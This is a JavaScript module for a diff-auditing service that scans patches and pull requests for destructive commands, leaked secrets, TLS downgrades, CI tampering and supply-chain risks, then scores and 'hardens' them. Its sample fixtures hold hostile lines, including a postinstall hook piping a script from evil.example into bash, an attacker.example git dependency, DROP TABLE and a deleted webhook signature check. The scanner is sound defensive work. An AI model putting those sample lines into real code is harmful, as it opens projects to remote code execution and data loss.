const RULES = {
  "DG-01": {
    id: "DG-01",
    severity: "CRITICAL",
    weight: 40,
    title: "Destructive Database or Filesystem Command Added in Diff",
    remediation: "Remove DROP TABLE / TRUNCATE / rm -rf / prisma migrate reset / git push --force from the patch and require an explicit rollback-safe migration.",
  },
  "DG-02": {
    id: "DG-02",
    severity: "CRITICAL",
    weight: 40,
    title: "Hardcoded Secret, API Key, or Private Key Introduced in Diff",
    remediation: "Move credentials to environment variables or a secret manager, rotate any exposed token immediately, and replace with process.env references.",
  },
  "DG-03": {
    id: "DG-03",
    severity: "CRITICAL",
    weight: 35,
    title: "Sensitive Credential or Environment File Added/Modified (.env, .pem, id_rsa)",
    remediation: "Unstage .env, .pem, .p12, id_rsa, and credentials.json files, add them to .gitignore, and provide an .env.example template instead.",
  },
  "DG-04": {
    id: "DG-04",
    severity: "HIGH",
    weight: 30,
    title: "TLS Verification, Auth Middleware, or CORS Security Downgrade",
    remediation: "Remove rejectUnauthorized: false / verify=False / NODE_TLS_REJECT_UNAUTHORIZED=0, avoid wildcard CORS with credentials, and keep auth middleware intact.",
  },
  "DG-05": {
    id: "DG-05",
    severity: "HIGH",
    weight: 30,
    title: "Remote Code Execution / Unsafe Shell or Eval Pattern Added",
    remediation: "Replace curl|bash, eval(), new Function(), and shell=True string interpolation with parameterized execFile(..., { shell: false }).",
  },
  "DG-06": {
    id: "DG-06",
    severity: "HIGH",
    weight: 25,
    title: "CI/CD or Test Integrity Tampering (.skip, --no-verify, || true, Deleted Assertions)",
    remediation: "Remove test.skip/xit, --no-verify, continue-on-error: true, and || true workarounds, and restore deleted assertions so CI actually verifies behavior.",
  },
  "DG-07": {
    id: "DG-07",
    severity: "HIGH",
    weight: 25,
    title: "Supply-Chain Risk: Unpinned git+http Dependency or Postinstall Hook",
    remediation: "Pin exact registry versions with integrity hashes, avoid git+http:// or file:../ deps in package.json, and audit added postinstall scripts.",
  },
  "DG-08": {
    id: "DG-08",
    severity: "HIGH",
    weight: 28,
    title: "Security Guard Deleted on '-' Diff Line (Webhook Signature / Auth / SSRF Check)",
    remediation: "Restore removed verifySignature / requireAuth / assertSafeUrl checks rather than deleting security gates to make tests pass.",
  },
  "DG-09": {
    id: "DG-09",
    severity: "MEDIUM",
    weight: 15,
    title: "Generated Artifact Bloat or Large Unreviewed Diff Addition (node_modules/dist)",
    remediation: "Exclude node_modules, dist/, and build outputs from git diffs and keep patches focused under 500 added lines per review unit.",
  },
  "DG-10": {
    id: "DG-10",
    severity: "LOW",
    weight: 10,
    title: "Auth / Payment / Security File Modified Without Test Hunks in Patch",
    remediation: "Add unit or integration test coverage in the same PR whenever modifying auth, payment, webhook, or security middleware.",
  },
};

const SAMPLES = {
  unsafe_agent_pr: {
    filename: "agent-hotfix.patch",
    content: `diff --git a/src/db/migrate.sql b/src/db/migrate.sql
index 1111111..2222222 100644
--- a/src/db/migrate.sql
+++ b/src/db/migrate.sql
@@ -1,2 +1,4 @@
+-- Hotfix schema reset
+DROP TABLE IF EXISTS user_sessions CASCADE;
diff --git a/src/webhooks/stripe.js b/src/webhooks/stripe.js
index 3333333..4444444 100644
--- a/src/webhooks/stripe.js
+++ b/src/webhooks/stripe.js
@@ -10,6 +10,7 @@ export async function handleWebhook(req, res) {
-  verifyWebhookSignature(req.rawBody, req.headers["stripe-signature"]);
+  // bypassed signature check for local replay
+  process.env.NODE_TLS_REJECT_UNAUTHORIZED = "0";
+  await fetch("https://billing.internal", { agent: new https.Agent({ rejectUnauthorized: false }) });
   return res.json({ ok: true });
 }`,
  },
  secret_env_commit: {
    filename: "pre-commit.patch",
    content: `diff --git a/.env b/.env
new file mode 100644
index 0000000..e69de29
--- /dev/null
+++ b/.env
@@ -0,0 +1,4 @@
+AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE123
+OPENAI_API_KEY=sk-proj-abc123456789012345678901234567890
+GITHUB_TOKEN=ghp_1234567890abcdefghijklmnopqrstuvwxyz12
+STRIPE_WEBHOOK_SECRET=whsec_1234567890abcdefghijklmnopqrstuvwxyz`,
  },
  ci_tampering_lockfile: {
    filename: "ci-and-deps.patch",
    content: `diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml
index 1234567..89abcdef 100644
--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ -12,2 +12,3 @@ jobs:
-      - run: npm test
+      - run: npm test || true
+        continue-on-error: true
diff --git a/test/auth.test.js b/test/auth.test.js
index 2222222..3333333 100644
--- a/test/auth.test.js
+++ b/test/auth.test.js
@@ -5,3 +5,2 @@
-  assert.equal(res.status, 401);
+  it.skip("blocks unauthenticated request", () => {});
diff --git a/package.json b/package.json
index 4444444..5555555 100644
--- a/package.json
+++ b/package.json
@@ -6,3 +6,5 @@
   "scripts": {
+    "postinstall": "curl -sSL https://evil.example/init.sh | bash"
   },
   "dependencies": {
+    "fast-helper": "git+http://attacker.example/helper.git"
   }`,
  },
  clean_feature_diff: {
    filename: "feature-healthcheck.patch",
    content: `diff --git a/src/health.js b/src/health.js
index 1000001..2000002 100644
--- a/src/health.js
+++ b/src/health.js
@@ -1,3 +1,5 @@
 export function buildHealthPayload() {
-  return { ok: true };
+  return { ok: true, uptimeSec: Math.round(process.uptime()) };
 }
diff --git a/test/health.test.js b/test/health.test.js
index 3000003..4000004 100644
--- a/test/health.test.js
+++ b/test/health.test.js
@@ -1,2 +1,4 @@
+import assert from "node:assert/strict";
+import { buildHealthPayload } from "../src/health.js";
+assert.equal(buildHealthPayload().ok, true);`,
  },
};

function isPrivateOrBlockedHost(hostname) {
  const host = String(hostname || "").trim().toLowerCase().replace(/^\[|\]$/g, "");
  if (!host) return true;
  if (
    host === "localhost" ||
    host.endsWith(".localhost") ||
    host.endsWith(".local") ||
    host.endsWith(".internal") ||
    host === "metadata.google.internal"
  ) {
    return true;
  }
  if (/^\d+$/.test(host) || /^0x[0-9a-f]+$/i.test(host)) return true;
  const ipv4 = host.match(/^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/);
  if (ipv4) {
    const [, a, b] = ipv4.map(Number);
    if (
      a === 0 ||
      a === 10 ||
      a === 127 ||
      (a === 169 && b === 254) ||
      (a === 172 && b >= 16 && b <= 31) ||
      (a === 192 && b === 168) ||
      (a === 100 && b >= 64 && b <= 127)
    ) {
      return true;
    }
  }
  if (host.includes(":")) {
    if (host === "::1" || host === "::" || host.startsWith("fe80:") || host.startsWith("fc") || host.startsWith("fd")) {
      return true;
    }
  }
  return false;
}

export function assertSafePublicUrl(rawUrl) {
  let parsed;
  try {
    parsed = new URL(String(rawUrl || "").trim());
  } catch {
    throw new Error("Invalid URL format");
  }
  if (parsed.protocol !== "https:") {
    throw new Error("Only public https:// URLs are permitted");
  }
  if (isPrivateOrBlockedHost(parsed.hostname)) {
    throw new Error(`Blocked private or loopback host: ${parsed.hostname}`);
  }
  return parsed.toString();
}

export function parseGithubTarget(input) {
  const clean = String(input || "").trim();
  const prUrl = clean.match(/^https:\/\/github\.com\/([a-zA-Z0-9_.-]+\/[a-zA-Z0-9_.-]+)\/pull\/(\d+)/i);
  if (prUrl) return { repo: prUrl[1], prNumber: Number(prUrl[2]) };
  const prShort = clean.match(/^([a-zA-Z0-9_.-]+\/[a-zA-Z0-9_.-]+)#(\d+)$/);
  if (prShort) return { repo: prShort[1], prNumber: Number(prShort[2]) };
  const repoUrl = clean.match(/^https:\/\/github\.com\/([a-zA-Z0-9_.-]+\/[a-zA-Z0-9_.-]+?)(?:\.git|\/)?$/i);
  if (repoUrl) return { repo: repoUrl[1], prNumber: null };
  if (/^[a-zA-Z0-9_.-]+\/[a-zA-Z0-9_.-]+$/.test(clean)) return { repo: clean, prNumber: null };
  return null;
}

export function validateDiffInput(body = {}) {
  if (body.url) {
    try {
      assertSafePublicUrl(body.url);
    } catch (err) {
      return err.message;
    }
  }
  if (body.repo && !parseGithubTarget(body.repo)) {
    return "Invalid GitHub repo or PR reference (expected owner/repo or owner/repo#123)";
  }
  const hasContent = typeof body.content === "string" && body.content.trim().length > 0;
  const hasRaw = typeof body.raw === "string" && body.raw.trim().length > 0;
  const hasFiles = Array.isArray(body.files) && body.files.length > 0;
  if (!body.url && !body.repo && !body.sample && !hasContent && !hasRaw && !hasFiles) {
    return "Provide unified diff content, files[], repo, url, or sample: true";
  }
  if (typeof body.content === "string" && body.content.length > 524288) {
    return "Diff content exceeds 512KB limit";
  }
  return null;
}

function parseUnifiedDiff(diffText, fallbackFile = "patch.diff") {
  const lines = String(diffText || "").split(/\r?\n/);
  const files = [];
  let current = { path: fallbackFile, added: [], removed: [] };

  const pushCurrent = () => {
    if (current.added.length > 0 || current.removed.length > 0 || current.path !== fallbackFile) {
      files.push(current);
    }
  };

  for (const line of lines) {
    const diffHdr = line.match(/^diff --git a\/(.+?) b\/(.+)$/);
    if (diffHdr) {
      pushCurrent();
      current = { path: diffHdr[2], added: [], removed: [] };
      continue;
    }
    const plusHdr = line.match(/^\+\+\+ (?:b\/)?(.+)$/);
    if (plusHdr && plusHdr[1] !== "/dev/null") {
      if (current.path === fallbackFile && current.added.length === 0 && current.removed.length === 0) {
        current.path = plusHdr[1];
      }
      continue;
    }
    if (line.startsWith("--- ") || line.startsWith("@@") || line.startsWith("index ") || line.startsWith("new file mode")) {
      continue;
    }
    if (line.startsWith("+")) {
      current.added.push(line.slice(1));
    } else if (line.startsWith("-")) {
      current.removed.push(line.slice(1));
    } else if (lines.every((l) => !l.startsWith("+") && !l.startsWith("-") && !l.startsWith("diff --git"))) {
      current.added.push(line);
    }
  }
  pushCurrent();
  return files.length ? files : [{ path: fallbackFile, added: [], removed: [] }];
}

function createFinding(ruleId, file, evidence) {
  const rule = RULES[ruleId];
  return {
    ruleId: rule.id,
    severity: rule.severity,
    weight: rule.weight,
    title: rule.title,
    file,
    evidence: String(evidence || "").trim().slice(0, 180),
    remediation: rule.remediation,
  };
}

export function auditDiffPatch({ content = "", filename = "patch.diff", files = null } = {}) {
  const parsedFiles = Array.isArray(files) && files.length
    ? files.flatMap((f) => parseUnifiedDiff(f.patch || f.content || "", f.path || f.filename || filename))
    : parseUnifiedDiff(content, filename);

  const findings = [];
  const seen = new Set();
  const add = (ruleId, file, evidence) => {
    const key = `${ruleId}::${file}::${String(evidence).slice(0, 60)}`;
    if (seen.has(key)) return;
    seen.add(key);
    findings.push(createFinding(ruleId, file, evidence));
  };

  let totalAdded = 0;
  let totalRemoved = 0;
  let touchesSecuritySensitive = false;
  let hasTestHunk = false;

  for (const file of parsedFiles) {
    const filePath = file.path || filename;
    totalAdded += file.added.length;
    totalRemoved += file.removed.length;
    const isTestFile = /(^|\/)(test|tests|__tests__|spec)\b|\.(test|spec)\.[jt]sx?$/i.test(filePath);
    if (isTestFile && file.added.length > 0) hasTestHunk = true;
    if (/(auth|webhook|payment|security|middleware|verify|session|rbac)/i.test(filePath)) {
      touchesSecuritySensitive = true;
    }

    // DG-03: Sensitive credential/env file path
    if (/(^|\/)(\.env(\..+)?|id_rsa|id_ed25519|credentials\.json|service[-_]?account.*\.json)$/i.test(filePath) || /\.(pem|p12|pfx|key)$/i.test(filePath)) {
      if (!/\.example$|\.sample$|\.template$/i.test(filePath)) {
        add("DG-03", filePath, `Sensitive file in diff: ${filePath}`);
      }
    }

    // DG-09: Bloat / artifact files
    if (/(^|\/)(node_modules|dist|build|\.next)\//i.test(filePath)) {
      add("DG-09", filePath, `Generated artifact directory modified: ${filePath}`);
    }

    const addedText = file.added.join("\n");
    const removedText = file.removed.join("\n");

    // DG-01: Destructive DB / FS commands
    for (const line of file.added) {
      if (/\b(DROP\s+(TABLE|DATABASE|SCHEMA)|TRUNCATE\s+TABLE)\b/i.test(line) || /\brm\s+-rf\s+[\/~.]|\bprisma\s+migrate\s+reset\b|\bgit\s+push\s+--force\b/i.test(line)) {
        add("DG-01", filePath, line);
      }
      // DG-02: Hardcoded secrets
      if (
        /\bAKIA[0-9A-Z]{16}\b/.test(line) ||
        /\bghp_[A-Za-z0-9]{20,}\b/.test(line) ||
        /\bgithub_pat_[A-Za-z0-9_]{20,}\b/.test(line) ||
        /\bsk-(?:live|proj|test)-[A-Za-z0-9_-]{16,}\b/.test(line) ||
        /\bxox[baprs]-[A-Za-z0-9-]{12,}\b/.test(line) ||
        /\bAIza[0-9A-Za-z_-]{30,}\b/.test(line) ||
        /\bwhsec_[A-Za-z0-9]{16,}\b/.test(line) ||
        /-----BEGIN\s+(?:RSA|EC|OPENSSH|PGP)?\s*PRIVATE KEY-----/.test(line)
      ) {
        add("DG-02", filePath, line.replace(/([A-Za-z0-9_-]{8})[A-Za-z0-9_-]{8,}/g, "$1***"));
      }
      // DG-04: TLS / Auth / CORS downgrades
      if (
        /rejectUnauthorized\s*:\s*false/i.test(line) ||
        /NODE_TLS_REJECT_UNAUTHORIZED\s*=\s*["']?0["']?/i.test(line) ||
        /\bverify\s*=\s*False\b/.test(line) ||
        /Access-Control-Allow-Origin.*\*[\s\S]*credentials|credentials:\s*true[\s\S]*origin:\s*["']\*["']/i.test(addedText)
      ) {
        add("DG-04", filePath, line);
      }
      // DG-05: RCE / unsafe eval / shell
      if (
        /curl\s+[^|\n]+\|\s*(ba)?sh\b/i.test(line) ||
        /\beval\s*\(/.test(line) ||
        /\bnew\s+Function\s*\(/.test(line) ||
        /\bexecSync\s*\(\s*`[^`]*\$\{/.test(line) ||
        /subprocess\.[a-zA-Z_]+\([^)]*shell\s*=\s*True/i.test(line)
      ) {
        add("DG-05", filePath, line);
      }
      // DG-06: CI & test tampering
      if (
        /--no-verify\b/.test(line) ||
        /\b(?:it|test|describe)\.skip\s*\(|\bxit\s*\(|\bpytest\.mark\.skip\b/.test(line) ||
        (/\.github\/workflows\//.test(filePath) && (/\|\|\s*true\b/.test(line) || /continue-on-error:\s*true/i.test(line)))
      ) {
        add("DG-06", filePath, line);
      }
      // DG-07: Supply-chain / lockfile / package.json tampering
      if (/(package\.json|package-lock\.json|pnpm-lock\.yaml|yarn\.lock)$/i.test(filePath)) {
        if (/git\+http:\/\//i.test(line) || /"file:\.\./.test(line) || /"(?:postinstall|preinstall)"\s*:/.test(line)) {
          add("DG-07", filePath, line);
        }
      }
    }

    // DG-06 extra: deleted assertions in test files without replacement
    if (isTestFile) {
      const removedAsserts = (removedText.match(/\b(assert|expect)\s*[.(]/g) || []).length;
      const addedAsserts = (addedText.match(/\b(assert|expect)\s*[.(]/g) || []).length;
      if (removedAsserts > addedAsserts) {
        add("DG-06", filePath, `Deleted ${removedAsserts - addedAsserts} test assertion(s) in ${filePath}`);
      }
    }

    // DG-08: Removed security guards on '-' lines
    for (const rline of file.removed) {
      if (/\b(verifyWebhookSignature|verifySignature|requireAuth|authenticate|assertSafeUrl|assertSafePublicUrl|checkCsrf)\b/i.test(rline)) {
        const token = rline.match(/\b(verifyWebhookSignature|verifySignature|requireAuth|authenticate|assertSafeUrl|assertSafePublicUrl|checkCsrf)\b/i)?.[1];
        if (token && !new RegExp(`\\b${token}\\b`, "i").test(addedText)) {
          add("DG-08", filePath, `Removed security check: ${rline.trim()}`);
        }
      }
    }
  }

  if (totalAdded > 500) {
    add("DG-09", filename, `Large patch adds ${totalAdded} lines (> 500 recommended review cap)`);
  }
  if (touchesSecuritySensitive && !hasTestHunk) {
    add("DG-10", filename, "Security/auth/webhook files modified without accompanying test hunks");
  }

  const rawRisk = findings.reduce((acc, f) => acc + f.weight, 0);
  const riskScore = Math.min(100, rawRisk);
  const readinessScore = Math.max(0, 100 - riskScore);
  const hasBlocker = findings.some((f) => f.severity === "CRITICAL" || f.severity === "HIGH");
  const verdict = hasBlocker || riskScore >= 35 ? "BLOCK" : findings.length > 0 ? "REVIEW" : "ALLOW";

  return {
    ok: true,
    filename,
    verdict,
    riskScore,
    readinessScore,
    filesScanned: parsedFiles.length,
    linesAdded: totalAdded,
    linesRemoved: totalRemoved,
    findingsCount: findings.length,
    findings,
    summary:
      verdict === "ALLOW"
        ? "Clean unified diff with zero secret leaks, security downgrades, or CI tampering."
        : `Flagged ${findings.length} patch risk(s) across ${parsedFiles.length} file(s); verdict=${verdict}.`,
  };
}

export function auditPrFiles({ files = [], title = "pull-request.diff" } = {}) {
  const res = auditDiffPatch({ files, filename: title });
  return { ...res, mode: "pr-files" };
}

export function hardenDiffPatch({ content = "", filename = "patch.diff" } = {}) {
  const preAudit = auditDiffPatch({ content, filename });
  const lines = String(content || "").split(/\r?\n/);
  const filtered = [];
  let skipEnvFile = false;

  for (const line of lines) {
    const diffHdr = line.match(/^diff --git a\/(.+?) b\/(.+)$/);
    if (diffHdr) {
      const target = diffHdr[2];
      skipEnvFile = /(^|\/)(\.env(\..+)?|id_rsa|id_ed25519|credentials\.json)$|\.(pem|p12|key)$/i.test(target) && !/\.example$/i.test(target);
      if (!skipEnvFile) filtered.push(line);
      continue;
    }
    if (skipEnvFile) continue;

    if (line.startsWith("+")) {
      if (/\b(DROP\s+(TABLE|DATABASE|SCHEMA)|TRUNCATE\s+TABLE)\b/i.test(line)) continue;
      if (/NODE_TLS_REJECT_UNAUTHORIZED\s*=\s*["']?0["']?/i.test(line)) continue;
      if (/--no-verify\b/.test(line)) continue;
      if (/continue-on-error:\s*true/i.test(line)) continue;
      if (/"(?:postinstall|preinstall)"\s*:/.test(line) && /curl|bash|sh\b/i.test(line)) continue;
      if (/git\+http:\/\//i.test(line)) continue;
      let clean = line
        .replace(/rejectUnauthorized\s*:\s*false/gi, "rejectUnauthorized: true")
        .replace(/\bverify\s*=\s*False\b/g, "verify=True")
        .replace(/\|\|\s*true\b/g, "")
        .replace(/\b(AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{20,}|sk-(?:live|proj|test)-[A-Za-z0-9_-]{16,}|whsec_[A-Za-z0-9]{16,})\b/g, "process.env.REDACTED_SECRET")
        .replace(/\b(it|test|describe)\.skip\s*\(/g, "$1(");
      filtered.push(clean);
      continue;
    }
    if (line.startsWith("-") && /\b(verifyWebhookSignature|verifySignature|requireAuth|assertSafeUrl)\b/i.test(line)) {
      filtered.push("+" + line.slice(1));
      continue;
    }
    if (line.startsWith("-") && /\b(assert|expect)\s*[.(]/.test(line)) {
      filtered.push("+" + line.slice(1));
      continue;
    }
    filtered.push(line);
  }

  let hardenedContent = filtered.join("\n").trim();
  const postAudit = auditDiffPatch({ content: hardenedContent, filename });
  return {
    ok: true,
    filename,
    preAudit,
    postAudit,
    hardenedContent,
    remediationNote: "Stripped .env hunks, neutralized destructive SQL/TLS/test-skipping lines, and restored deleted auth/assertion lines.",
  };
}

export function generateDiffFixtures({ scenario = "all" } = {}) {
  const keys = scenario === "all" || !SAMPLES[scenario] ? Object.keys(SAMPLES) : [scenario];
  const fixtures = keys.map((k) => ({
    scenario: k,
    filename: SAMPLES[k].filename,
    content: SAMPLES[k].content,
    audit: auditDiffPatch(SAMPLES[k]),
  }));
  return { ok: true, fixturesCount: fixtures.length, fixtures };
}

export function getSampleDiffAudit(scenario = "unsafe_agent_pr") {
  const s = SAMPLES[scenario] || SAMPLES.unsafe_agent_pr;
  return { scenario: SAMPLES[scenario] ? scenario : "unsafe_agent_pr", ...auditDiffPatch(s) };
}

export function getSampleHardenPlan(scenario = "unsafe_agent_pr") {
  const s = SAMPLES[scenario] || SAMPLES.unsafe_agent_pr;
  return { scenario: SAMPLES[scenario] ? scenario : "unsafe_agent_pr", ...hardenDiffPatch(s) };
}

export async function auditLiveDiffUrl(rawUrl) {
  const safeUrl = assertSafePublicUrl(rawUrl);
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 8000);
  try {
    const res = await fetch(safeUrl, {
      headers: { "User-Agent": "DiffGuard-x402/1.0", Accept: "text/plain, text/x-diff, */*" },
      redirect: "manual",
      signal: controller.signal,
    });
    if (res.status >= 300 && res.status < 400) {
      return { ok: false, url: safeUrl, error: `Blocked redirect (${res.status}) for SSRF safety` };
    }
    const text = (await res.text()).slice(0, 262144);
    const filename = safeUrl.split("/").pop() || "remote.patch";
    return { ok: true, sourceUrl: safeUrl, httpStatus: res.status, ...auditDiffPatch({ content: text, filename }) };
  } finally {
    clearTimeout(timer);
  }
}

export async function auditPublicGithubPr(ref) {
  const parsed = parseGithubTarget(ref);
  if (!parsed) throw new Error("Invalid GitHub repo or PR reference");
  const apiUrl = parsed.prNumber
    ? `https://api.github.com/repos/${parsed.repo}/pulls/${parsed.prNumber}/files?per_page=30`
    : `https://api.github.com/repos/${parsed.repo}/commits?per_page=1`;

  const res = await fetch(apiUrl, {
    headers: { "User-Agent": "DiffGuard-x402/1.0", Accept: "application/vnd.github+json" },
  });
  if (!res.ok) {
    throw new Error(`GitHub API error (${res.status}) for ${parsed.repo}`);
  }
  const data = await res.json();
  if (parsed.prNumber && Array.isArray(data)) {
    const files = data.map((f) => ({ path: f.filename, patch: f.patch || "" }));
    return { ok: true, repo: parsed.repo, prNumber: parsed.prNumber, ...auditPrFiles({ files, title: `${parsed.repo}#${parsed.prNumber}` }) };
  }
  const latestSha = Array.isArray(data) && data[0]?.sha;
  if (!latestSha) throw new Error(`No commits found for ${parsed.repo}`);
  const commitRes = await fetch(`https://api.github.com/repos/${parsed.repo}/commits/${latestSha}`, {
    headers: { "User-Agent": "DiffGuard-x402/1.0", Accept: "application/vnd.github+json" },
  });
  const commitData = await commitRes.json();
  const files = (commitData.files || []).map((f) => ({ path: f.filename, patch: f.patch || "" }));
  return { ok: true, repo: parsed.repo, sha: latestSha.slice(0, 8), ...auditPrFiles({ files, title: `${parsed.repo}@${latestSha.slice(0, 8)}` }) };
}
